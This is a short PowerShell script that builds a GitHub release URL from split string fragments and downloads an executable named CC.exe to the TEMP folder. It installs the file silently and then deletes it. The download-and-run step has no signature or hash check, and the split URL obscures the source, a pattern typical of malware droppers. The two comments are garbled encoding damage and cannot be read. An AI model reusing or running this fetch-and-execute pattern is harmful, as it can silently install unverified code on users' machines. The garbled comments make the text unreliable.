#  Ã„Ì⁄ «·—«»ÿ »ÿ—Ìﬁ…  „‰⁄ «ﬁ ÿ«⁄Â ‰Â«∆Ì«
$Parts = @(
    "https:/",
    "github.com",
    "egypt6262",
    "Mohamed",
    "releases",
    "download",
    "v.1",
    "CC.exe"
)
$InstallerUrl = $Parts -join "/"
$TempFile = "$env:TEMP\CC.exe"

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

Write-Host "Downloading from: $InstallerUrl" -ForegroundColor Yellow
Invoke-WebRequest -Uri $InstallerUrl -OutFile $TempFile -UseBasicParsing

# «· Õﬁﬁ „‰ √‰ «·„·› «·„Õ„¯· »—‰«„Ã ÕﬁÌﬁÌ Ê·Ì” ’›Õ… Œÿ√
if ((Get-Item $TempFile).Length -lt 50000) {
    Write-Host "Error: Downloaded file is too small (likely an HTML error page, check your Tag v.1 and file name CC.exe)." -ForegroundColor Red
    Remove-Item $TempFile -Force
    exit
}

Write-Host "Installing CC.exe silently..." -ForegroundColor Cyan
Start-Process -FilePath $TempFile -ArgumentList "/S" -Wait

Remove-Item -Path $TempFile -Force
Write-Host "Installation completed successfully!" -ForegroundColor Green
